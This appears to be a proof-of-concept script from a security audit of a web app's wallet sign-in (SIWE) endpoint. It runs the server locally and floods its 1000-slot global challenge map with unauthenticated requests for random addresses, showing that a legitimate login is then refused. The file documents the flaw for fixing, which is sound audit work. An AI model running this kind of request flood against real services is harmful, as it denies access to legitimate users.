/**
 * Counter-audit PR #9-12 — finding CA3-01.
 *
 * createWalletChallenges() in experiments/atara-mvp/wallet-auth.mjs keeps a single
 * in-process Map of pending SIWE challenges, capped at CHALLENGE_LIMIT = 1000,
 * shared by every caller (no per-IP / per-address accounting).
 *
 * This script shows that an unauthenticated caller can fill all 1000 slots with
 * cheap POST /api/auth/wallet/challenge requests for throwaway addresses, after
 * which every other wallet-login attempt (including a legitimate owner's) is
 * refused with 429 challenge_limit until slots expire (5 min TTL) — and the
 * attacker can keep refilling forever.
 *
 * Run from experiments/atara-mvp after `npm install`:
 *   node ../../security-audit/counter-audit-pr9-12/adversarial/01-wallet-challenge-flood-dos.mjs
 */
import { createMvpApp } from "../../../experiments/atara-mvp/server.mjs";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const dataDir = mkdtempSync(join(tmpdir(), "atara-dos-poc-"));
const app = await createMvpApp({ dataFile: join(dataDir, "state.json"), adminCode: "x".repeat(16) });
await new Promise(resolve => app.server.listen(0, "127.0.0.1", resolve));
const port = app.server.address().port;
const base = `http://127.0.0.1:${port}`;

function randomAddr() {
  const hex = [...Array(40)].map(() => Math.floor(Math.random() * 16).toString(16)).join("");
  return "0x" + hex;
}

let filled = 0;
for (let i = 0; i < 1000; i++) {
  const res = await fetch(base + "/api/auth/wallet/challenge", {
    method: "POST",
    headers: { "content-type": "application/json", host: `127.0.0.1:${port}` },
    body: JSON.stringify({ address: randomAddr(), chainId: 84532 }),
  });
  if (res.ok) filled++;
}
console.log("Attacker filled", filled, "of 1000 challenge slots (global map, no per-IP limit)");

const legit = await fetch(base + "/api/auth/wallet/challenge", {
  method: "POST",
  headers: { "content-type": "application/json", host: `127.0.0.1:${port}` },
  body: JSON.stringify({ address: randomAddr(), chainId: 84532 }),
});
const body = await legit.json();
console.log("Legitimate user's login attempt status:", legit.status, body);
if (legit.status === 429 && body.error === "challenge_limit") {
  console.log("*** DoS CONFIRMED: legitimate SIWE login locked out by an unauthenticated flood ***");
  process.exitCode = 1;
} else {
  console.log("Could not reproduce — legitimate login was not blocked.");
}

app.server.close();
